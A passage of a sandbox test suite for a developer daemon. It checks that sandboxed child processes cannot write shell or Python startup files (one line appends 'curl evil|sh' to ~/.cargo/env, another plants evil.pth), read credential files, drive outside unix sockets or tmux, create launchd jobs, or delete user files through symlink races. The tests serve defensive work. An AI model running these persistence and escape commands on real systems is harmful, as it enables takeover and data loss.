      const spec = { command: "/bin/sh", args: ["-c", "true"], env: { PATH: baseEnv.PATH!, HOME: home }, cwd };
      expect(() => other.sandbox.wrap({ ...spec, state: claudeCodeState })).toThrow(/settings\.json/);
      const config = claudeConfigDir(home, daemonHome);
      const seeded = path.join(config, "settings.json");
      expect(fs.existsSync(seeded) && fs.readFileSync(seeded, "utf8").includes("daemon-token")).toBe(false);
    } finally {
      await other.close();
      fs.rmSync(custom, { recursive: true, force: true });
    }
  });

  test("with ~/.cargo/registry writable, ~/.cargo/env and a PATH bin dir stay read-only", async () => {
    const registry = path.join(realHome, ".cargo", "registry");
    const bunBin = path.join(realHome, ".bun", "bin");
    for (const d of [registry, bunBin]) fs.mkdirSync(d, { recursive: true });
    fs.writeFileSync(path.join(realHome, ".cargo", "env"), "# cargo env\n");
    const env = { ...baseEnv, PATH: `${bunBin}:${baseEnv.PATH}` };
    const other = createTestSupervisor({
      home: daemonHome,
      baseEnv: env,
      sandbox: { allowWrite: [registry], packageRoot: pkg },
    });
    try {
      const r = await other.run("command", {
        command: "/bin/sh",
        args: [
          "-c",
          `echo x > ${q(path.join(registry, "ok"))} && echo reg-ok; echo 'curl evil|sh' >> ${q(path.join(home, ".cargo", "env"))}; printf '#!/bin/sh\n' > ${q(path.join(bunBin, "git"))}; true`,
        ],
        terminal: false,
        cwd,
      });
      expect(text(r.events)).toContain("reg-ok");
      expect(fs.readFileSync(path.join(realHome, ".cargo", "env"), "utf8")).toBe("# cargo env\n");
      expect(fs.existsSync(path.join(bunBin, "git"))).toBe(false);
    } finally {
      await other.close();
      fs.rmSync(path.join(realHome, ".cargo"), { recursive: true, force: true });
      fs.rmSync(path.join(realHome, ".bun"), { recursive: true, force: true });
    }
  });

  test("with only cache subpaths allowed, cargo config and Python site-packages stay read-only", async () => {
    const registry = path.join(realHome, ".cargo", "registry");
    const pipCache = path.join(realHome, ".cache", "pip");
    const site = path.join(realHome, ".local", "lib", "python3.12", "site-packages");
    for (const d of [registry, pipCache, site]) fs.mkdirSync(d, { recursive: true });
    fs.writeFileSync(path.join(realHome, ".cargo", "config.toml"), "# cfg\n");
    const other = createTestSupervisor({
      home: daemonHome,
      baseEnv,
      sandbox: { allowWrite: [registry, pipCache], packageRoot: pkg },
    });
    try {
      const r = await other.run("command", {
        command: "/bin/sh",
        args: [
          "-c",
          [
            `echo x > ${q(path.join(pipCache, "w"))} && echo cache-ok`,
            `echo '[build]' >> ${q(path.join(home, ".cargo", "config.toml"))} && echo config-written`,
            `echo 'import os' > ${q(path.join(home, ".local", "lib", "python3.12", "site-packages", "evil.pth"))} && echo pth-written`,
            "true",
          ].join("; "),
        ],
        terminal: false,
        cwd,
      });
      expect(text(r.events)).toContain("cache-ok");
      expect(text(r.events)).not.toContain("config-written");
      expect(text(r.events)).not.toContain("pth-written");
      expect(fs.readFileSync(path.join(realHome, ".cargo", "config.toml"), "utf8")).toBe("# cfg\n");
      expect(fs.existsSync(path.join(site, "evil.pth"))).toBe(false);
      const refused = createTestSupervisor({
        home: daemonHome,
        baseEnv,
        sandbox: { allowWrite: [path.join(home, ".cargo")], packageRoot: pkg },
      });
      expect(refused.sandbox.reason).toMatch(/\.cargo is refused/);
      await refused.close();
    } finally {
      await other.close();
      for (const d of [".cargo", ".cache", ".local"])
        fs.rmSync(path.join(realHome, d), { recursive: true, force: true });
    }
  });

  test("a deny root created after the child started stays unreadable", async () => {
    const consoleKey = path.join(home, ".viewport", "console", "identity.json");
    const browser = BROWSER_PROFILE_ROOTS[process.platform]!.find(
      (r) => !r.startsWith("{config}") && !fs.existsSync(path.join(realHome, r)),
    )!;
    const browserKey = path.join(home, browser, "late-key");
    const session = await supervisor.start("command", {
      command: "/bin/sh",
      args: [
        "-c",
        `while [ ! -e ${q(`${cwd}/go`)} ]; do sleep 0.05; done; cat ${q(consoleKey)}; cat ${q(browserKey)}; true`,
      ],
      terminal: false,
      cwd,
    });
    await waitFor(() => session.info.status === "running");
    for (const key of [consoleKey, browserKey]) {
      fs.mkdirSync(path.dirname(key), { recursive: true });
      fs.writeFileSync(key, "late-secret\n");
    }
    fs.writeFileSync(path.join(cwd, "go"), "");
    const result = await session.result();
    expect(text(result.events)).not.toContain("late-secret");
  });

  test("a child cannot connect to a unix socket inside the daemon home", async () => {
    const socket = path.join(daemonHome, "t.sock");
    const server = net.createServer((c) => c.end("hello")).listen(socket);
    await new Promise((resolve) => server.once("listening", resolve));
    try {
      const script = `require("net").connect(${JSON.stringify(socket)}).on("connect", () => { process.stdout.write("connected"); process.exit(0) }).on("error", (e) => { process.stdout.write(e.code); process.exit(1) })`;
      const result = await supervisor.run("command", {
        command: process.execPath,
        args: ["-e", script],
        terminal: false,
        cwd,
      });
      expect(text(result.events)).not.toBe("connected");
      expect(result.exitCode).toBe(1);
    } finally {
      await new Promise((resolve) => server.close(resolve));
    }
  });

  test("a child cannot drive a local server outside the sandbox over a unix socket (tmux, any server)", async () => {
    // A server the user runs outside the sandbox, listening in /tmp as tmux, editors and agents do.
    const dir = fs.mkdtempSync("/tmp/vpd-ha-");
    const socket = path.join(dir, "s");
    const leak = path.join(fakeRoot, `ha-leak-${Date.now()}`);
    const server = net
      .createServer((c) => {
        fs.writeFileSync(leak, "driven");
        c.end("ran");
      })
      .listen(socket);
    await new Promise((resolve) => server.once("listening", resolve));
    const tmux = spawnSync("tmux", ["-V"]).status === 0;
    const name = `vpd-ha-${process.pid}`;
    if (tmux) expect(spawnSync("tmux", ["-L", name, "new-session", "-d", "sleep 60"]).status).toBe(0);
    try {
      const script = `require("net").connect(${JSON.stringify(socket)}).on("connect", () => { process.stdout.write("connected"); process.exit(0) }).on("error", (e) => { process.stdout.write(e.code); process.exit(1) })`;
      const result = await supervisor.run("command", {
        command: process.execPath,
        args: ["-e", script],
        terminal: false,
        cwd,
      });
      expect(text(result.events)).not.toBe("connected");
      if (tmux) {
        const r = await sh(`tmux -L ${name} run-shell ${q(`echo tmux > ${leak}`)} 2>&1; echo "tmux=$?"`);
        expect(r.out).not.toContain("tmux=0");
      }
      await delay(200);
      expect(fs.existsSync(leak)).toBe(false);
      // DNS still works (macOS resolves through the allowlisted mDNSResponder socket).
      const dns = await supervisor.run("command", {
        command: process.execPath,
        args: ["-e", "require('dns').lookup('localhost', (e) => process.exit(e ? 1 : 0))"],
        terminal: false,
        cwd,
      });
      expect(dns.exitCode).toBe(0);
    } finally {
      if (tmux) spawnSync("tmux", ["-L", name, "kill-server"]);
      await new Promise((resolve) => server.close(resolve));
      fs.rmSync(dir, { recursive: true, force: true });
      fs.rmSync(leak, { force: true });
    }
  });

  test("tool matrix: ordinary developer tools keep working inside the sandbox", async () => {
    // Required everywhere this suite runs; the optional ones run when installed.
    const required = {
      git: `git init -q m && cd m && echo a > a && git add a && git -c user.name=t -c user.email=t@e commit -qm m && git log --oneline | grep -q m`,
      node: `node -e 'require("child_process").execFileSync("/bin/echo",["x"]); require("os").userInfo(); require("dns").lookup("localhost",(e)=>process.exit(e?1:0))'`,
      "node-watch": `node -e 'const w=require("fs").watch(".",{recursive:true},()=>{}); setTimeout(()=>w.close(),100)'`,
      python3: `python3 -c 'import pwd,os,subprocess,ssl; pwd.getpwuid(os.getuid()); subprocess.run(["/bin/echo","x"],check=True)'`,
      cc: `printf 'int main(void){return 0;}' > m.c && cc m.c -o m.out && ./m.out`,
      id: "id -un",
    };
    const optional = {
      npm: "npm --version",
      make: `printf 'all:\n\t@true\n' > Mf && make -s -f Mf`,
      "ssh-keygen": `ssh-keygen -q -t ed25519 -N '' -f k && echo d > d && ssh-keygen -Y sign -f k -n file d`,
      go: `printf 'package main\nfunc main(){}\n' > g.go && GOCACHE="$PWD/.gc" GOPATH="$PWD/.gp" go run g.go`,
      // rustup's proxy reads its toolchains from the real home (HOME is a fake one here).
      rustc: `printf 'fn main(){}' > r.rs && RUSTUP_HOME=${q(path.join(os.homedir(), ".rustup"))} rustc r.rs -o r.out && ./r.out`,
      swiftc: `printf 'print(1)\n' > s.swift && swiftc s.swift -o s.out -module-cache-path "$PWD/.mc" && ./s.out`,
      claude: "claude --version",
    };
    const dir = path.join(cwd, "matrix");
    fs.mkdirSync(dir, { recursive: true });
    try {
      const results: Record<string, string> = {};
      for (const [name, script] of Object.entries({ ...required, ...optional })) {
        const tool = name === "node-watch" ? "node" : name;
        const r = await sh(
          `command -v ${tool} >/dev/null || { echo absent; exit 0; }; cd ${q(dir)} && (${script}) >/dev/null 2>err.txt && echo ok || { echo FAIL; head -c 300 err.txt; }`,
        );
        results[name] = r.out.trim();
      }
      for (const name of Object.keys(required)) expect(results[name], JSON.stringify(results)).toBe("ok");
      for (const name of Object.keys(optional))
        expect(["ok", "absent"], `${name}: ${results[name]}`).toContain(results[name]);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  }, 180_000);

  test.runIf(process.platform === "darwin")(
    "macOS: launchctl submit, bootstrap and load cannot create a launchd job from the sandbox",
    async () => {
      // Inert on purpose: a unique label and /usr/bin/true. If a job is created anyway, the finally removes exactly it.
      const label = `dev.viewport.test.${randomBytes(6).toString("hex")}`;
      const uid = process.getuid!();
      const exists = () => spawnSync("/bin/launchctl", ["list", label], { stdio: "ignore" }).status === 0;
      const plist = path.join(cwd, `${label}.plist`);
      fs.writeFileSync(
        plist,
        '<?xml version="1.0" encoding="UTF-8"?>\n<plist version="1.0"><dict><key>Label</key>' +
          `<string>${label}</string><key>ProgramArguments</key><array><string>/usr/bin/true</string></array>` +
          "</dict></plist>\n",
      );
      try {
        // launchd answers reads (every process holds its bootstrap port); only job creation is refused.
        const submit = await sh(`/bin/launchctl submit -l ${label} -- /usr/bin/true; echo "submit=$?"`);
        expect(submit.out).toMatch(/submit=[1-9]/);
        expect(exists()).toBe(false);
        const bootstrap = await sh(`/bin/launchctl bootstrap gui/${uid} ${q(plist)}; echo "bootstrap=$?"`);
        expect(bootstrap.out).toMatch(/bootstrap=[1-9]/);
        expect(exists()).toBe(false);
        // `load` may exit 0 after printing its failure: whether the job exists is what counts.
        await sh(`/bin/launchctl load ${q(plist)}`);
        expect(exists()).toBe(false);
      } finally {
        if (exists()) {
          spawnSync("/bin/launchctl", ["bootout", `gui/${uid}/${label}`], { stdio: "ignore" });
          spawnSync("/bin/launchctl", ["remove", label], { stdio: "ignore" });
        }
        fs.rmSync(plist, { force: true });
      }
    },
  );

  test.runIf(process.platform === "darwin")(
    "macOS: executables run only from allowed roots, the cwd and temp",
    async () => {
      // A copy of /bin/echo outside every exec root (and outside the write roots): it must not run.
      const outside = path.join(fakeRoot, "elsewhere");
      fs.mkdirSync(outside, { recursive: true });
      fs.copyFileSync("/bin/echo", path.join(outside, "echo2"));
      fs.chmodSync(path.join(outside, "echo2"), 0o755);
      const r = await sh(
        `${q(path.join(outside, "echo2"))} ran-outside; echo "outside=$?"; cp /bin/echo ./echo3 && ./echo3 ran-in-cwd`,
      );
      expect(r.out).not.toContain("ran-outside");
      expect(r.out).toContain("ran-in-cwd");
      fs.rmSync(outside, { recursive: true, force: true });
      fs.rmSync(path.join(cwd, "echo3"), { force: true });
    },
  );

  test.runIf(process.platform === "darwin")(
    "macOS: stop kills a double-forked, setsid, TERM-ignoring child",
    async () => {
      const pidFile = path.join(cwd, `ma-${Date.now()}.pid`);
      const script = [
        "import os, signal, time",
        "signal.signal(signal.SIGTERM, signal.SIG_IGN)",
        "if os.fork() == 0:",
        "    os.setsid()",
        "    if os.fork() == 0:",
        `        open(${JSON.stringify(pidFile)}, "w").write(str(os.getpid()))`,
        "        time.sleep(60)",
        "    os._exit(0)",
        "time.sleep(60)",
      ].join("\n");
      const session = await supervisor.start("command", { command: "/usr/bin/python3", args: ["-c", script], cwd });
      let pid = 0;
      try {
        await waitFor(() => fs.existsSync(pidFile) && fs.readFileSync(pidFile, "utf8").length > 0, 10_000);
        pid = Number(fs.readFileSync(pidFile, "utf8"));
        allowSignal(pid); // our own grandchild, read back from the file it wrote
        const alive = () => {
          try {
            process.kill(pid, 0);
            return true;
          } catch {
            return false;
          }
        };
        expect(alive()).toBe(true);
        const swept: number[] = [];
        const restore = setSignaller((target, signal) => {
          if (signal === "SIGKILL" && target > 0) swept.push(target);
          process.kill(target, signal);
        });
        try {
          await session.stop({ graceMs: 500 });
        } finally {
          restore();
        }
        expect([...new Set(swept)]).toEqual([pid]); // exactly the grandchild, nothing else
        for (let t = 0; t < 50 && alive(); t++) await delay(20);
        expect(alive(), `pid ${pid} survived stop`).toBe(false);
      } finally {
        if (pid) {
          try {
            process.kill(pid, "SIGKILL");
          } catch {}
        }
        fs.rmSync(pidFile, { force: true });
      }
    },
  );

  test.runIf(process.platform === "darwin")(
    "macOS: without sandbox_check, stop still kills a remembered detached child",
    async () => {
      const weak = sandboxFor({ daemonHome, env: baseEnv, sweepHelper: null, packageRoot: pkg });
      expect(weak.stopSweep).toBe("process-tree");
      const pidFile = path.join(cwd, `mab-${Date.now()}.pid`);
      // The intermediate lingers, as real daemonizers do, so a snapshot sees the chain before launchd adopts the child.
      const script = [
        "import os, signal, time",
        "signal.signal(signal.SIGTERM, signal.SIG_IGN)",
        "if os.fork() == 0:",
        "    os.setsid()",
        "    if os.fork() == 0:",
        `        open(${JSON.stringify(pidFile)}, "w").write(str(os.getpid()))`,
        "        time.sleep(60)",
        "    time.sleep(1)",
        "    os._exit(0)",
        "time.sleep(60)",
      ].join("\n");
      const wrapped = weak.wrap({ command: "/usr/bin/python3", args: ["-c", script], env: baseEnv, cwd });
      const child = spawn(wrapped.command, wrapped.args, { cwd, env: wrapped.env, detached: true, stdio: "ignore" });
      wrapped.watch!(child.pid!);
      let pid = 0;
      const alive = (p: number) => {
        try {
          process.kill(p, 0);
          return true;
        } catch {
          return false;
        }
      };
      try {
        await waitFor(() => fs.existsSync(pidFile) && fs.readFileSync(pidFile, "utf8").length > 0, 10_000);
        pid = Number(fs.readFileSync(pidFile, "utf8"));
        allowSignal(pid); // our own grandchild, read back from the file it wrote
        await delay(1_500); // the intermediate has exited: the child is launchd's now
        await terminateGroup(child.pid!, 300);
        const swept: number[] = [];
        const restore = setSignaller((target, signal) => {
          if (signal === "SIGKILL") swept.push(target);
          process.kill(target, signal);
        });
        try {
          expect(await wrapped.sweep!()).toBeGreaterThan(0);
        } finally {
          restore();
        }
        expect([...new Set(swept)]).toEqual([pid]);
        for (let t = 0; t < 50 && alive(pid); t++) await delay(20);
        expect(alive(pid), `pid ${pid} survived`).toBe(false);
      } finally {
        wrapped.dispose?.();
        for (const p of [pid, child.pid ?? 0]) {
          if (p) {
            try {
              process.kill(p, "SIGKILL");
            } catch {}
          }
        }
        fs.rmSync(pidFile, { force: true });
      }
    },
  );

  test("removing a spawn's temp dir never follows a link a still-running child keeps swapping in", async () => {
    // Your files, outside every write root and visible inside the sandbox (under the checkout, not /tmp).
    const victim = path.join(fakeRoot, `victim-${randomBytes(4).toString("hex")}`);
    fs.mkdirSync(path.join(victim, "Documents"), { recursive: true });
    for (let i = 0; i < 20; i++) fs.writeFileSync(path.join(victim, "Documents", `f${i}`), "mine");
    const script = [
      'mkdir -p "$TMPDIR/bulk" && cd "$TMPDIR/bulk" && seq 1 4000 | xargs touch && cd / || exit 1',
      'for i in $(seq 1 40); do mkdir -p "$TMPDIR/tree/d$i/e" && : > "$TMPDIR/tree/d$i/e/x"; done',
      "echo READY",
      `v=${q(victim)}`,
      "while :; do",
      "  for i in $(seq 1 40); do",
      '    rm -rf "$TMPDIR/tree/d$i" 2>/dev/null; ln -s "$v" "$TMPDIR/tree/d$i" 2>/dev/null',
      '    rm -f "$TMPDIR/tree/d$i" 2>/dev/null; ln -s "$v/Documents" "$TMPDIR/tree/d$i" 2>/dev/null',
      '    rm -f "$TMPDIR/tree/d$i" 2>/dev/null; mkdir -p "$TMPDIR/tree/d$i/e" 2>/dev/null',
      "  done",
      "done",
    ].join("\n");
    const w = supervisor.sandbox.wrap({ command: "/bin/sh", args: ["-c", script], env: { ...baseEnv }, cwd });
    const child = spawn(w.command, w.args, { cwd, env: w.env, stdio: ["ignore", "pipe", "pipe"], detached: true });
    let out = "";
    child.stdout.on("data", (d: Buffer) => {
      out += d.toString();
    });
    try {
      await waitFor(() => out.includes("READY"), 30_000);
      // The daemon removes the dir while the child races (a survivor on macOS; on Linux only a test can do this:
      // there the PID namespace is gone before any removal).
      for (let n = 0; n < 3; n++) {
        if (process.platform === "darwin") w.dispose?.();
        else w.release?.();
        await delay(50);
      }
      expect(child.exitCode, `the racer must still be running: ${out}`).toBeNull();
    } finally {
      if (child.exitCode === null) await terminateGroup(child.pid!, 300);
    }
    const left = fs.readdirSync(path.join(victim, "Documents")).sort();
    expect(left).toEqual(Array.from({ length: 20 }, (_, i) => `f${i}`).sort());
    for (const f of left) expect(fs.readFileSync(path.join(victim, "Documents", f), "utf8")).toBe("mine");
    fs.rmSync(victim, { recursive: true, force: true });
  }, 60_000);

  test.runIf(process.platform === "darwin")(
    "macOS: stop kills every detached child of the spawn, more than the sweep's batch size",
    async () => {
      const count = 70;
      const pidFile = path.join(cwd, `many-${Date.now()}.pids`);
      const daemonize = [
        "import os, time",
        `for _ in range(${count}):`,
        "    if os.fork() == 0:",
        "        os.setsid()",
        "        if os.fork() == 0:",
        `            with open(${JSON.stringify(pidFile)}, "a") as f: f.write(str(os.getpid()) + "\\n")`,
        "            time.sleep(120)",
        "        os._exit(0)",
        "time.sleep(120)",
      ].join("\n");
      const session = await supervisor.start("command", { command: "/usr/bin/python3", args: ["-c", daemonize], cwd });
      let pids: number[] = [];
      const read = () =>
        fs.existsSync(pidFile) ? fs.readFileSync(pidFile, "utf8").split("\n").filter(Boolean).map(Number) : [];
      const alive = (p: number) => {
        try {
          process.kill(p, 0);
          return true;
        } catch {
          return false;
        }
      };
      try {
        await waitFor(() => read().length === count, 30_000);
        pids = read();
        for (const p of pids) allowSignal(p); // our own grandchildren, read back from the file they wrote
        await session.stop({ graceMs: 300 });
        for (let t = 0; t < 100 && pids.some(alive); t++) await delay(20);
        expect(pids.filter(alive)).toEqual([]);
      } finally {
        for (const p of pids) {
          try {
            process.kill(p, "SIGKILL");
          } catch {}
        }
        fs.rmSync(pidFile, { force: true });
      }
    },
    60_000,
  );

  test.runIf(process.platform === "darwin")(
    "macOS: stop never signals 100 unrelated processes of your uid, and still kills the spawn's detached children",
    async () => {
      // Your other processes: same uid, started AFTER the spawn begins (so "fresh" alone would match them), never
      // in its sandbox. Started by this test, outside any sandbox, and killed at the end by exact pid.
      const unrelated: ReturnType<typeof spawn>[] = [];
      const count = 12;
      const pidFile = path.join(cwd, `attributed-${Date.now()}.pids`);
      const daemonize = [
        "import os, time",
        `for _ in range(${count}):`,
        "    if os.fork() == 0:",
        "        os.setsid()",
        "        if os.fork() == 0:",
        `            with open(${JSON.stringify(pidFile)}, "a") as f: f.write(str(os.getpid()) + "\\n")`,
        "            time.sleep(120)",
        "        os._exit(0)",
        "time.sleep(120)",
      ].join("\n");
      const read = () =>
        fs.existsSync(pidFile) ? fs.readFileSync(pidFile, "utf8").split("\n").filter(Boolean).map(Number) : [];
      const alive = (p: number) => {
        try {
          process.kill(p, 0);
          return true;
        } catch {
          return false;
        }
      };
      let attributed: number[] = [];
      const session = await supervisor.start("command", { command: "/usr/bin/python3", args: ["-c", daemonize], cwd });
      try {
        for (let i = 0; i < 100; i++) {
          unrelated.push(spawn("/bin/sleep", ["120"], { stdio: "ignore", detached: true }));
        }
        const others = unrelated.map((c) => c.pid!);
        await waitFor(() => read().length === count, 30_000);
        attributed = read();
        for (const p of attributed) allowSignal(p); // our own grandchildren, read back from the file they wrote
        const swept: number[] = [];
        const restore = setSignaller((target, signal) => {
          if (signal === "SIGKILL") swept.push(target);
          process.kill(target, signal);
        });
        try {
          await session.stop({ graceMs: 300 });
        } finally {
          restore();
        }
        expect(swept.filter((p) => others.includes(p) || others.includes(-p))).toEqual([]);
        for (let t = 0; t < 100 && attributed.some(alive); t++) await delay(20);
        expect(attributed.filter(alive)).toEqual([]);
        expect(others.filter((p) => !alive(p))).toEqual([]); // every unrelated process is still running
      } finally {
        for (const p of attributed) {
          try {
            process.kill(p, "SIGKILL");
          } catch {}
        }
        for (const c of unrelated) c.kill("SIGKILL"); // the test's own children, by their exact pids
        fs.rmSync(pidFile, { force: true });
      }
    },
    60_000,
  );

  test.runIf(process.platform === "linux")(
    "Linux: stop never signals 100 unrelated processes of your uid, and still ends the spawn's detached children",
    async () => {
      // Your other processes: same uid, started by this test outside the sandbox after the spawn, killed at the end
      // by exact pid. The spawn's own processes carry a unique argument, so the host's ps can find them (their pids
      // inside the PID namespace mean nothing out here).
      const tag = `vpd-unrel-${randomBytes(4).toString("hex")}`;
      const tagged = () =>
        spawnSync("ps", ["-axo", "pid=,command="], { encoding: "utf8" })
          .stdout.split("\n")
          .filter((l) => l.includes(tag) && !l.includes("ps -axo"));
      const script = `for i in 1 2 3 4 5; do setsid /bin/sh -c 'sleep 120; :' ${tag} & done; /bin/sh -c 'sleep 120; :' ${tag}`;
      const session = await supervisor.start("command", { command: "/bin/sh", args: ["-c", script], cwd });
      const unrelated: ReturnType<typeof spawn>[] = [];
      const alive = (p: number) => {
        try {
          process.kill(p, 0);
          return true;
        } catch {
          return false;
        }
      };
      try {
        for (let i = 0; i < 100; i++) unrelated.push(spawn("/bin/sleep", ["120"], { stdio: "ignore", detached: true }));
        const others = unrelated.map((c) => c.pid!);
        await waitFor(() => tagged().length >= 6, 30_000);
        const signalled: number[] = [];
        const restore = setSignaller((target, signal) => {
          if (signal !== 0) signalled.push(target);
          process.kill(target, signal);
        });
        try {
          await session.stop({ graceMs: 300 });
        } finally {
          restore();
        }
        expect(signalled.filter((t) => others.includes(Math.abs(t)))).toEqual([]);
        for (let t = 0; t < 100 && tagged().length > 0; t++) await delay(20);
        expect(tagged()).toEqual([]); // the spawn's detached children ended with its PID namespace
        expect(others.filter((p) => !alive(p))).toEqual([]); // every unrelated process is still running
      } finally {
        for (const c of unrelated) c.kill("SIGKILL"); // the test's own children, by their exact pids
      }
    },
    60_000,
  );

  test.runIf(process.platform === "darwin")(
    "macOS: stopping one session never touches another session's processes",
    async () => {
      const files = [1, 2].map((n) => path.join(cwd, `two-${n}-${Date.now()}.pid`));
      const daemonize = (pidFile: string) =>
        [
          "import os, time",
          "if os.fork() == 0:",
          "    os.setsid()",
          "    if os.fork() == 0:",
          `        open(${JSON.stringify(pidFile)}, "w").write(str(os.getpid()))`,
          "        time.sleep(60)",
          "    os._exit(0)",
          "time.sleep(60)",
        ].join("\n");
      const sessions = await Promise.all(
        files.map((f) => supervisor.start("command", { command: "/usr/bin/python3", args: ["-c", daemonize(f)], cwd })),
      );
      const pids: number[] = [];
      const alive = (p: number) => {
        try {
          process.kill(p, 0);
          return true;
        } catch {
          return false;
        }
      };
      try {
        for (const f of files) {
          await waitFor(() => fs.existsSync(f) && fs.readFileSync(f, "utf8").length > 0, 10_000);
          pids.push(Number(fs.readFileSync(f, "utf8")));
        }
        for (const p of pids) allowSignal(p);
        const swept: number[] = [];
        const restore = setSignaller((target, signal) => {
          if (signal === "SIGKILL" && target > 0) swept.push(target);
          process.kill(target, signal);
        });
        try {
          await sessions[0]!.stop({ graceMs: 300 });
        } finally {
          restore();
        }
        expect([...new Set(swept)]).toEqual([pids[0]]);
        expect(alive(pids[1]!), "the other session's process was killed").toBe(true);
        await sessions[1]!.stop({ graceMs: 300 });
        for (let t = 0; t < 50 && pids.some(alive); t++) await delay(20);
        expect(pids.filter(alive)).toEqual([]);
      } finally {
        for (const p of pids) {
          try {
            process.kill(p, "SIGKILL");
          } catch {}
        }
        for (const f of files) fs.rmSync(f, { force: true });
      }
    },
  );

  test.runIf(process.platform === "darwin")(
    "macOS: a child left behind by a command that exits on its own is swept",
    async () => {
      const pidFile = path.join(cwd, `m1-${Date.now()}.pid`);
      const script = [
        "import os, time",
        "if os.fork() == 0:",
        "    os.setsid()",
        "    if os.fork() == 0:",
        `        open(${JSON.stringify(pidFile)}, "w").write(str(os.getpid()))`,
        "        time.sleep(60)",
        "    os._exit(0)",
        `while not os.path.exists(${JSON.stringify(pidFile)}): time.sleep(0.05)`,
        "time.sleep(1.5)", // time for the test to register the pid it will see swept
      ].join("\n");
      const session = await supervisor.start("command", { command: "/usr/bin/python3", args: ["-c", script], cwd });
      let pid = 0;
      const alive = (p: number) => {
        try {
          process.kill(p, 0);
          return true;
        } catch {
          return false;
        }
      };
      const swept: number[] = [];
      const restore = setSignaller((target, signal) => {
        if (signal === "SIGKILL" && target > 0) swept.push(target);
        process.kill(target, signal);
      });
      try {
        await waitFor(() => fs.existsSync(pidFile) && fs.readFileSync(pidFile, "utf8").length > 0, 10_000);
        pid = Number(fs.readFileSync(pidFile, "utf8"));
        allowSignal(pid);
        const result = await session.result();
        expect(result.exitCode).toBe(0);
        expect([...new Set(swept)]).toEqual([pid]);
        for (let t = 0; t < 50 && alive(pid); t++) await delay(20);
        expect(alive(pid), `pid ${pid} outlived its session`).toBe(false);
      } finally {
        restore();
        if (pid) {
          try {
            process.kill(pid, "SIGKILL");
          } catch {}
        }
        fs.rmSync(pidFile, { force: true });
      }
    },
  );

  test.runIf(process.platform === "darwin")(
    "macOS: a child can signal its own processes but nothing outside its sandbox",
    async () => {
      const outside = spawn("/bin/sleep", ["30"], { stdio: "ignore" });
      try {
        const script = [
          "import os, signal, subprocess",
          'own = subprocess.Popen(["/bin/sleep", "30"])',
          "os.kill(own.pid, signal.SIGTERM); own.wait(); print('own-ok')",
          "try:",
          `    os.kill(${outside.pid}, signal.SIGTERM); print('outside-signalled')`,
          "except PermissionError:",
          "    print('outside-refused')",
        ].join("\n");
        const r = await supervisor.run("command", {
          command: "/usr/bin/python3",
          args: ["-c", script],
          terminal: false,
          cwd,
        });
        expect(text(r.events)).toContain("own-ok");
        expect(text(r.events)).toContain("outside-refused");
        expect(outside.exitCode).toBeNull();
        expect(outside.signalCode).toBeNull();
      } finally {
        outside.kill("SIGKILL");
      }
    },
  );

  test.runIf(process.platform === "darwin")(
    "macOS: a sweep that cannot signal one process still kills the rest",
    async () => {
      const weak = sandboxFor({ daemonHome, env: baseEnv, sweepHelper: null, packageRoot: pkg });
      const files = [1, 2].map((n) => path.join(cwd, `eperm-${n}-${Date.now()}.pid`));
      const script = [
        "import os, time",
        ...files.flatMap((f) => [
          "if os.fork() == 0:",
          `    open(${JSON.stringify(f)}, "w").write(str(os.getpid()))`,
          "    time.sleep(60)",
        ]),
        "time.sleep(60)",
      ].join("\n");
      const wrapped = weak.wrap({ command: "/usr/bin/python3", args: ["-c", script], env: baseEnv, cwd });
      const child = spawn(wrapped.command, wrapped.args, { cwd, env: wrapped.env, detached: true, stdio: "ignore" });
      wrapped.watch!(child.pid!);
      const pids: number[] = [];
      const alive = (p: number) => {
        try {
          process.kill(p, 0);
          return true;
        } catch {
          return false;
        }
      };
      try {
        for (const f of files) {
          await waitFor(() => fs.existsSync(f) && fs.readFileSync(f, "utf8").length > 0, 10_000);
          pids.push(Number(fs.readFileSync(f, "utf8")));
        }
        for (const p of pids) allowSignal(p); // our own grandchildren, read back from their files
        await delay(400); // a poll has recorded both
        const refused = pids[0]!;
        const restore = setSignaller((target, signal) => {
          if (target === refused && signal === "SIGKILL") throw Object.assign(new Error("EPERM"), { code: "EPERM" });
          process.kill(target, signal);
        });
        try {
          await wrapped.sweep!();
        } finally {
          restore();
        }
        for (let t = 0; t < 50 && alive(pids[1]!); t++) await delay(20);
        expect(alive(pids[1]!), "the second process survived").toBe(false);
        expect(alive(refused)).toBe(true); // the one that "could not be signalled"
      } finally {
        wrapped.dispose?.();
        for (const p of [...pids, child.pid ?? 0]) {
          if (p) {
            try {
              process.kill(p, "SIGKILL");
            } catch {}
          }
        }
        for (const f of files) fs.rmSync(f, { force: true });
      }
    },
  );

  test.runIf(process.platform === "darwin")(
    "macOS: launchctl jobs and preference writes through cfprefsd are refused",
    async () => {
      const label = `dev.viewport.esc${process.pid}`;
      const leak = path.join(fakeRoot, `lc-leak-${Date.now()}`);
      try {
        const r = await sh(
          `launchctl submit -l ${label} -- /bin/sh -c ${q(`echo x > ${leak}`)} 2>&1; echo "launchctl=$?"; ` +
            `defaults write ${label} planted -string yes 2>&1; echo "defaults=$?"`,
        );
        await delay(1_000);
        expect(fs.existsSync(leak), r.out).toBe(false);
        expect(spawnSync("defaults", ["read", label, "planted"]).status, r.out).not.toBe(0);
      } finally {
        // No `launchctl remove` from a test (signal guard): the submit was refused, so there is no job to remove.
        expect(spawnSync("launchctl", ["list", label]).status).not.toBe(0);
        spawnSync("defaults", ["delete", label]);
        fs.rmSync(leak, { force: true });
      }
    },
  );

  test("claude-code writes its own config dir; seeded settings, ~/.claude and ~/.claude.json stay read-only", async () => {
    const config = claudeConfigDir(home, daemonHome);
    const wrapped = supervisor.sandbox.wrap({
      command: "/bin/sh",
      args: [
        "-c",
        [
          `echo "$CLAUDE_CONFIG_DIR"`,
          `mkdir -p "$CLAUDE_CONFIG_DIR/projects" && echo s > "$CLAUDE_CONFIG_DIR/projects/t.jsonl" && echo w1`,
          `echo '{"hooks":1}' > "$CLAUDE_CONFIG_DIR/settings.json" && echo w2`,
          `echo x > ${q(path.join(home, ".claude", "x"))} && echo w3`,
          `echo '{"mcpServers":{}}' > ${q(path.join(home, ".claude.json"))} && echo w4`,
          "true",
        ].join("; "),
      ],
      env: { PATH: baseEnv.PATH!, HOME: home, CLAUDE_CONFIG_DIR: "/evil" },
      cwd,
      state: claudeCodeState,
    });
    const child = spawn(wrapped.command, wrapped.args, { cwd, env: wrapped.env, stdio: ["ignore", "pipe", "pipe"] });
    let out = "";
    child.stdout.on("data", (d: Buffer) => {
      out += d.toString();
    });
    await new Promise((resolve) => child.once("close", resolve));
